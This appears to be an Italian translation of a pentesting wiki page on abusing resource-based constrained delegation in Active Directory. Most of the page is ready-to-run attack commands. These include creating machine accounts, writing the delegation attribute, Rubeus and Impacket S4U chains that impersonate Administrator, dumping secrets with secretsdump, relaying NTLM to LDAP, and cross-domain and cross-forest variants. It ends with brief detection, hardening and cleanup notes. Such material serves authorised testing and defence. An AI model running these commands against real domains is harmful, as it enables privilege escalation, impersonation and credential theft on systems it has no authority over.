# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>Delega vincolata basata sulle risorse

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>Nozioni di base sulla delega vincolata basata sulle risorse

La delega vincolata basata sulle risorse (RBCD) è simile alla [delega vincolata](constrained-delegation.md), ma la direzione dell'attendibilità è invertita. La delega vincolata tradizionale registra a quali servizi un'entità può delegare; la RBCD registra nella **risorsa di destinazione** quali entità possono impersonare utenti presso di essa.<sup>[[12]](#references)</sup>

L'attributo _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ dell'oggetto di destinazione contiene un descrittore di sicurezza che identifica le entità autorizzate ad agire per conto di altre identità su tale risorsa.

Un'altra differenza importante è che un'entità con sufficienti **autorizzazioni di scrittura su un account computer** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` e diritti simili) potrebbe essere in grado di impostare _**msDS-AllowedToActOnBehalfOfOtherIdentity**_. La configurazione della delega vincolata tradizionale richiede normalmente un accesso amministrativo con privilegi più elevati.<sup>[[1]](#references)</sup>

Più precisamente, la modifica delle impostazioni della delega vincolata classica è normalmente subordinata al diritto `SeEnableDelegationPrivilege` su un controller di dominio, un diritto generalmente detenuto dagli amministratori con privilegi elevati. La RBCD sposta la decisione sul descrittore di sicurezza dell'oggetto di destinazione, quindi l'accesso in scrittura alla proprietà pertinente dell'oggetto computer può essere sufficiente, senza tale diritto utente.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>Nuovi concetti

Il flag **`TrustedToAuthForDelegation`** in `userAccountControl` viene spesso descritto come prerequisito per **S4U2Self**, ma questa descrizione è incompleta.\
Un'entità servizio con un SPN può richiedere S4U2Self anche senza il flag. Con `TrustedToAuthForDelegation`, il ticket di servizio restituito è **inoltrabile**; senza, normalmente il ticket è **non inoltrabile**.<sup>[[5]](#references)</sup>

La delega vincolata tradizionale rifiuta un **TGS non inoltrabile** nel passaggio S4U2Proxy. La RBCD può accettare quel ticket S4U2Self quando il descrittore di sicurezza della destinazione autorizza il servizio richiedente.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>Struttura dell'attacco

> Se si dispone di **privilegi equivalenti alla scrittura** su un **account computer**, potrebbe essere possibile ottenere accesso privilegiato a quel computer.

Si supponga che l'aggressore disponga già di **privilegi equivalenti alla scrittura sull'oggetto computer vittima**.

1. L'aggressore **compromette** un account con un **SPN** oppure **ne crea uno** («Servizio A»). Per impostazione predefinita, un utente di dominio autenticato può creare fino a 10 oggetti computer, come stabilito da **_MachineAccountQuota_**; un oggetto computer fornisce automaticamente SPN utilizzabili.
2. L'aggressore **abusa del proprio privilegio WRITE** sul computer vittima (Servizio B) per configurare la **delega vincolata basata sulle risorse in modo da consentire a ServiceA di impersonare qualsiasi utente** su quel computer vittima (Servizio B).
3. L'aggressore usa Rubeus per eseguire un **attacco S4U completo** (S4U2Self e S4U2Proxy) dal Servizio A al Servizio B per un utente **con accesso privilegiato al Servizio B**.
   1. S4U2Self (dall'account SPN compromesso o creato): richiedere un **TGS che rappresenti Administrator per il Servizio A** (non inoltrabile).
   2. S4U2Proxy: usare quel **TGS non inoltrabile** per richiedere un ticket di servizio che rappresenti **Administrator** per l'**host vittima**.
   3. Il ticket non inoltrabile può comunque funzionare in questo flusso RBCD perché Service A è autorizzato nel descrittore di sicurezza della risorsa di destinazione.
4. L’attaccante può eseguire un **pass-the-ticket** e **impersonare** l’utente per ottenere **accesso al ServiceB della vittima**.<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` chiude la via predefinita per la creazione di computer, ma non rimuove i diritti di scrittura sull’oggetto computer di destinazione né il controllo di un account esistente. Un utente ordinario controllato, privo di SPN, può talvolta essere usato come entità delegante tramite il [metodo U2U senza SPN](#spn-less-cross-domain--cross-forest-rbcd), anche all’interno dello stesso dominio. Questa via richiede comunque un diritto di scrittura RBCD effettivo, il controllo delle credenziali dell’utente delegante, un’identità impersonata delegabile, un comportamento di cifratura Kerberos compatibile e una modifica dell’hash NT che interrompa l’account. Considerate questi elementi come prerequisiti distinti: un attributo RBCD vuoto o una quota pari a zero, da soli, non dimostrano né il successo né la sicurezza.

Un descrittore RBCD esistente può anche indicare un **gruppo** anziché direttamente il computer delegante. Se controllate un account computer con SPN e potete aggiungerlo al gruppo, la nuova appartenenza può fornire il percorso di delega senza modificare l’attributo RBCD del computer di destinazione. Prima di concludere che il percorso funzioni, verificate l’ACL effettiva di scrittura dell’appartenenza del gruppo (inclusi gli ACE di negazione), l’appartenenza annidata e l’aggiornamento del token, il SID trustee del descrittore, le restrizioni di delega dell’account impersonato e lo SPN del servizio di destinazione.

Per verificare _**MachineAccountQuota**_ del dominio, potete usare:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>Attacco

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>Creazione di un oggetto computer

Potete creare un oggetto computer nel dominio usando **[powermad](https://github.com/Kevin-Robertson/Powermad):**<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>Configurazione della delega vincolata basata sulle risorse

**Uso del modulo PowerShell di Active Directory**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**Uso di powerview**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>Esecuzione di un attacco S4U completo (Windows/Rubeus)

Per prima cosa, abbiamo creato il nuovo oggetto Computer con la password `123456`, quindi ci serve l’hash di quella password:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

Verranno stampati gli hash RC4 e AES per quell’account.\
Ora è possibile eseguire l’attacco:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Potete generare ticket aggiuntivi per altri servizi con una sola richiesta usando il parametro `/altservice` di Rubeus:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Gli utenti possono essere contrassegnati come **«Account sensibile e non delegabile».** Se questo flag è attivo, l’account non può essere impersonato tramite questo flusso di delega. BloodHound mostra questa proprietà durante l’analisi.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Strumenti Linux: RBCD end-to-end con Impacket (2024 e versioni successive)

Se lavorate da Linux, potete eseguire l’intera catena RBCD usando gli strumenti ufficiali di Impacket:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

Note
- Se è obbligatoria la firma LDAP/LDAPS, usate `impacket-rbcd -use-ldaps ...`.
- Preferisci chiavi AES; molti domini moderni limitano RC4. Sia Impacket sia Rubeus supportano flussi basati solo su AES.
- Impacket può riscrivere `sname` ("AnySPN") per alcuni strumenti, ma, quando possibile, usa lo SPN corretto (ad es. CIFS/LDAP/HTTP/HOST/MSSQLSvc).

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>RBCD riflessivo per un delegante Kerberos-only senza SPN

Un utente compromesso con **`msDS-AllowedToDelegateTo` ma senza SPN né `TrustedToAuthForDelegation`** non può produrre il ticket di prova inoltrabile necessario per [delega vincolata solo Kerberos](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) con S4U2Self ordinario.<sup>[[1]](#references)[[18]](#references)</sup> Se quell'utente può scrivere RBCD sul proprio **oggetto AD** , un account con SPN controllato dall'attaccante può delegare prima *all'utente* .<sup>[[1]](#references)[[18]](#references)</sup> Questo passaggio RBCD produce un ticket inoltrabile per l'utente impersonato verso l'account senza SPN, che diventa la prova per un secondo S4U2Proxy verso uno SPN presente nell'elenco di delega classica consentita dell'account compromesso.<sup>[[18]](#references)[[19]](#references)</sup>

Per il primo passaggio senza SPN, la richiesta S4U2Proxy dell'account di supporto deve usare **U2U**: `enc-tkt-in-skey` fa sì che il KDC cifri il ticket con la chiave di sessione TGT del delegante, invece di cercare una chiave SPN.<sup>[[18]](#references)[[19]](#references)</sup> Il KDC richiede anche il bit RBCD in `PA-PAC-OPTIONS`, il TGT del delegante e il ticket di prova S4U2Self.<sup>[[18]](#references)[[20]](#references)</sup> Il fork di Impacket `getST.py` dell'autore aggiunge `-nospn` e `-tgt` per questa richiesta; il supporto per `-nospn`/`-tgt` è incluso nella PR #2324 di Impacket upstream, quindi usa il fork collegato, senza presumere che la versione standard di `getST.py` supporti questo passaggio.<sup>[[18]](#references)[[20]](#references)</sup>

Questo esempio presuppone che `svc_web` sia compromesso, possa modificare il proprio attributo RBCD e sia autorizzato a delegare a `host/dc01.corp.local`. Presuppone inoltre che sia possibile creare un account di supporto con SPN, che RC4 sia consentito e che l'utente `Administrator` selezionato sia delegabile. Richiedi un **TGT RC4** usando l'hash NT dell'account compromesso. Esegui il **primo** `getST.py` dal fork dell'autore; esamina l'output di `describeTicket.py` e inserisci qui sotto la relativa **chiave di sessione del TGT RC4** . L'ultimo `getST.py` può essere quello standard di Impacket. Richiedi il TGT **prima** di modificare l'hash NT; questa modifica interrompe il servizio dell'account finché non viene reimpostata la password.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

A differenza del [percorso RBCD senza SPN riportato di seguito](#spn-less-cross-domain--cross-forest-rbcd), questa catena usa l'account senza SPN come **destinatario RBCD e poi come delegante KCD classico**. È comunque necessario un altro account controllato con uno SPN. Se `MachineAccountQuota=0`, è possibile usare al posto del nuovo computer un account con SPN già controllato; la quota zero, da sola, non impedisce questo percorso.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>RBCD tra domini e foreste

Se il **principal delegante** che controlli si trova in un **dominio diverso** (o persino in una **foresta diversa**) rispetto al **computer risorsa**, l'abuso riguarda comunque **RBCD**, ma il flusso dei ticket non è più il consueto `S4U2Self -> S4U2Proxy` a dominio singolo.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>RBCD tra domini: configura il principal esterno tramite SID

Quando imposti `msDS-AllowedToActOnBehalfOfOtherIdentity` da un **dominio diverso**, la macchina o l'utente esterno potrebbe **non essere risolvibile per nome** nell'LDAP del dominio di destinazione. In tal caso, configura la voce di delega usando il **SID** del principal esterno anziché il suo sAMAccountName/UPN.

Ciò è particolarmente rilevante quando si inoltra NTLM a LDAP con `ntlmrelayx.py`:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` indica a `ntlmrelayx.py` di trattare `--escalate-user` come un SID, requisito necessario quando l'account delegante appartiene a un dominio diverso da quello di destinazione.
- Anche se lo strumento stampa `User not found in LDAP`, la modifica della delega può comunque riuscire perché il descrittore di sicurezza memorizza direttamente il SID esterno.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>RBCD tra domini: sequenza S4U tra realm

Una volta che il principal esterno è in `msDS-AllowedToActOnBehalfOfOtherIdentity`, il flusso operativo tra domini è:<sup>[[9]](#references)[[13]](#references)</sup>

1. Ottenere un **TGT** per il principal delegante dal suo dominio.
2. Richiedere un **TGT di referral** per `krbtgt/<target-domain>`.
3. Richiedere un **referral S4U2Self tra realm** per l'utente impersonato sul controller di dominio di destinazione.
4. Richiedere il ticket **S4U2Self** effettivo per quell'utente nel dominio delegante.
5. Eseguire **S4U2Proxy** nel dominio delegante per ottenere un ticket di referral per il dominio di destinazione.
6. Eseguire l'ultimo **S4U2Proxy** sul controller di dominio di destinazione per ottenere il ticket di servizio per `cifs/host.target`, `host/host.target`, ecc.

Ecco perché gli strumenti Linux standard spesso non funzionano con RBCD tra domini:<sup>[[9]](#references)</sup>
- il **realm** della richiesta potrebbe dover essere diverso dal realm del TGT usato nel `TGS-REQ`
- la catena richiede **passaggi S4U2Proxy indipendenti**, non solo `S4U2Self` o `S4U2Self` seguito immediatamente da un singolo `S4U2Proxy`

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>RBCD tra domini da Linux

Synacktiv ha pubblicato un'implementazione di Impacket `getST.py` che riproduce da Linux la sequenza tra realm gestendo esplicitamente i due KDC:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

A livello operativo, i nuovi argomenti sono:
- `-dc-ip`: controller di dominio del dominio **delegante**
- `-targetdomain`: dominio del **computer risorsa**
- `-targetdc`: controller di dominio del dominio della **risorsa**

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>Limitazioni di RBCD tra foreste

RBCD tra foreste presenta una limitazione importante: **l'utente impersonato deve appartenere alla stessa foresta del principal delegante**. In altre parole, se l'account computer che controlli si trova in `valhalla.local` e la risorsa di destinazione è in `asgard.local`, in genere **non puoi** impersonare utenti arbitrari di `asgard.local` per accedere a quella risorsa tramite RBCD.<sup>[[9]](#references)</sup>

È comunque sfruttabile quando:
- l'utente della **foresta delegante** è **amministratore locale** (o dispone di altri privilegi) sull'host della risorsa nell'altra foresta
- un trust consente il percorso di autenticazione richiesto e il SID esterno viene accettato nel descrittore di sicurezza del computer di destinazione

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>Particolarità del protocollo RBCD tra foreste

La RBCD tra foreste non è semplicemente «tra domini più un trust». Il flusso osservato presenta due particolarità che gli strumenti più comuni storicamente non rilevano:<sup>[[9]](#references)</sup>

1. Una richiesta **S4U2Proxy** aggiuntiva che imposta **`PA-PAC-OPTIONS=branch-aware`**
2. Un ticket di servizio finale che può essere restituito usando **RC4** anche quando sono stati richiesti altri tipi di crittografia

Il flusso pratico è il seguente:

1. Ottenere un TGT per il principal delegante nella foresta A.
2. Richiedere **S4U2Self** per l'utente impersonato nella foresta A.
3. Richiedere **S4U2Proxy** nella foresta A per ottenere un TGT di referral per la foresta B.
4. Inviare una seconda richiesta **S4U2Proxy** nella foresta A **senza** il ticket S4U2Self come ticket aggiuntivo, ma con `branch-aware` abilitato, per ottenere un altro TGT di referral per la foresta B.
5. Facoltativamente, richiedere un normale ticket di servizio nella foresta B per il principal delegante (questo ticket non è necessario per l'abuso finale).
6. Usare i ticket di referral dei passaggi 3 e 4 per richiedere il ticket **S4U2Proxy** finale nella foresta B, per l'utente della foresta A impersonato, verso lo SPN di destinazione.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>RBCD tra foreste da Linux

Lo stesso ramo di Synacktiv Impacket aggiunge un'opzione `-forest` per questa logica:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>RBCD ricorsiva tra più domini (3 o più domini)

Nelle **foreste con più domini**, sia **S4U2Self** sia **S4U2Proxy** possono essere **ricorsivi** , invece di fermarsi dopo un solo referral:

- **S4U2Self ricorsivo**: la prima richiesta `S4U2Self` viene inviata al **dominio dell'utente impersonato**; i passaggi intermedi tra domini padre e figlio vengono attraversati con normali referral `TGS-REQ` per `krbtgt/<REALM>`, e la **`S4U2Self` finale** viene inviata nel **dominio del principal delegante**.
- Ciò significa che **avere semplicemente un TGT** per un account computer può essere sufficiente per impersonare un **amministratore di un altro dominio della stessa foresta** e richiedere `cifs/host`, `host/host`, `wsman/host` ecc.
- **S4U2Proxy ricorsivo** segue la catena di trust allo stesso modo: i passaggi intermedi riutilizzano il ticket precedente come TGT mentre richiedono il referral `krbtgt/<REALM>` successivo; solo l'ultimo passaggio restituisce il ticket di servizio finale.<sup>[[10]](#references)</sup>

Un esempio pratico nella stessa foresta è:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>RBCD tra domini/foreste senza SPN

Se il **principal delegante è un utente senza SPN**, l'ultima richiesta ricorsiva `S4U2Self` non riesce e restituisce **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**. La soluzione alternativa consiste nel **riprovare solo l'ultimo passaggio come `S4U2Self+U2U`**.<sup>[[10]](#references)</sup>

Breve riepilogo della catena di abuso:

1. Autenticati con l'**hash NT** per spingere il KDC a usare **RC4-HMAC (etype 23)**.
2. Richiedi prima **`-self -u2u`** e conserva questo ticket separatamente da quello del successivo passaggio proxy.
3. Estrai la **chiave di sessione del TGT** con `describeTicket.py`.
4. Sostituisci l'**hash NT** dell'utente con quella **chiave di sessione** usando `changepasswd.py -newhashes <session_key>`.
5. Riutilizza il ticket `S4U2Self+U2U` come **`-additional-ticket`** durante una richiesta **`-proxy`** separata.

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Avvertenze operative:

- Quando il **primo hop attendibile è già un'altra foresta**, preferisci l'algoritmo **consapevole dei rami** (`getST.py ... -forest`) per riprodurre il comportamento nativo di Windows. Se la foresta esterna viene raggiunta solo **più avanti** nella catena, il flusso ricorsivo non consapevole dei rami potrebbe comunque funzionare.<sup>[[9]](#references)</sup>
- Nei controller di dominio **Windows Server 2022/2025** recenti, l'imposizione di RC4 può non riuscire con **`KDC_ERR_ETYPE_NOSUPP`** a causa della deprecazione di RC4; ciò può rendere **impossibile RBCD senza SPN** , anche se la classica RBCD basata su SPN continua a funzionare con AES.<sup>[[15]](#references)</sup>
- Esegui **`S4U2Self+U2U` prima di modificare l'hash/la password dell'utente**: `SamrChangePasswordUser` **non** ricalcola le chiavi AES Kerberos dell'account, quindi modificare prima la password può compromettere le successive richieste di ticket.<sup>[[14]](#references)</sup>
- L'account impersonato deve comunque essere **delegabile**: **Utenti protetti** e gli account con **`NOT_DELEGATED`** / **«L'account è sensibile e non può essere delegato»** bloccano la catena.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>Note sul rilevamento e sul rafforzamento della sicurezza

- I percorsi RBCD tra domini e foreste vengono ancora creati di solito tramite **abuso delle ACL** o **relay verso LDAP**. Imposta **la firma LDAP** e **il channel binding LDAP** sui controller di dominio per interrompere i percorsi di configurazione più comuni.
- Controlla chi può scrivere `msDS-AllowedToActOnBehalfOfOtherIdentity` sugli oggetti computer e risolvi i SID memorizzati, inclusi quelli dei **principal di sicurezza esterni**.
- Negli ambienti con molte relazioni di trust, verifica **l'autenticazione selettiva**, **il filtraggio dei SID** e se gli utenti di una foresta esterna dispongono di diritti di **amministratore locale** sugli host che ospitano le risorse.

### <span class="translation-source-anchor" id="accessing"></span>Accesso

L'ultima riga di comando eseguirà **l'intero attacco S4U e inietterà il TGS** dalla sessione dell'Amministratore a quella dell'host vittima in **memoria**.\
In questo esempio è stato richiesto all'Amministratore un TGS per il servizio **CIFS** , quindi sarà possibile accedere a **C$**:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>Abuso di diversi ticket di servizio

Scopri i [**ticket di servizio disponibili qui**](silver-ticket.md#available-services).

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>Enumerazione, verifica e pulizia

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>Elencare i computer con RBCD configurata

PowerShell (decodifica dell'SD per risolvere i SID):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (lettura o svuotamento con un solo comando):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>Pulizia / reimpostazione RBCD

- PowerShell (cancellare l’attributo):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Errori Kerberos

- **`KDC_ERR_ETYPE_NOTSUPP`**: significa che Kerberos è configurato per non usare DES o RC4 e stai fornendo solo l’hash RC4. Fornisci a Rubeus almeno l’hash AES256 (oppure fornisci semplicemente gli hash RC4, AES128 e AES256). Esempio: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** durante `-self` per un utente normale: probabilmente il principal delegante **non ha alcuno SPN**. Riprova l’**ultimo hop** come **`S4U2Self+U2U`** invece che come un normale `S4U2Self`.<sup>[[10]](#references)</sup>
- **`KDC_ERR_ETYPE_NOSUPP`** durante **RBCD senza SPN**: i controller di dominio recenti potrebbero rifiutare il percorso **RC4-HMAC** forzato, richiesto dal trucco `S4U2Self+U2U` + sostituzione della chiave di sessione. Prova invece un percorso RBCD classico **basato su SPN** con AES.<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: significa che l’orario del computer corrente è diverso da quello del controller di dominio e Kerberos non funziona correttamente.
- **`preauth_failed`**: significa che il nome utente e gli hash forniti non consentono l’accesso. Potresti aver dimenticato di inserire "$" nel nome utente quando hai generato gli hash (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- **`KDC_ERR_BADOPTION`** durante S4U2Proxy: controlla le restrizioni di delega dell’account impersonato, il flag forwardable del ticket di evidenza e se KCD classica o il descrittore RBCD della destinazione autorizzano questo hop. Si tratta di un **errore dei criteri di delega del KDC**, non di una verifica che il servizio di destinazione sia in esecuzione o che l’utente disponga di accesso a livello applicativo. Uno SPN di destinazione non registrato produce normalmente **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** .<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>Note, relay e alternative

- Puoi anche scrivere il descrittore di sicurezza RBCD tramite AD Web Services (ADWS) se LDAP è filtrato. Vedi:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Le catene di relay Kerberos terminano spesso con RBCD per ottenere SYSTEM locale in un solo passaggio. Vedi alcuni esempi pratici end-to-end:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- Se la firma LDAP e il channel binding sono **disabilitati** e puoi creare un account computer, strumenti come **KrbRelayUp** possono inoltrare a LDAP un’autenticazione Kerberos indotta, impostare `msDS-AllowedToActOnBehalfOfOtherIdentity` per il tuo account computer sull’oggetto computer di destinazione, e impersonare immediatamente **Administrator** tramite S4U da una macchina esterna.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Scodinzolare al cane: abusare della delega vincolata basata sulle risorse per attaccare Active Directory](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [Un’altra considerazione sulla delega – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Delega vincolata basata sulle risorse Kerberos: compromissione dell’oggetto computer](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – Abuso della delega vincolata basata sulle risorse](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberosity ha ucciso il dominio: panoramica offensiva di Kerberos](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (ufficiale)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
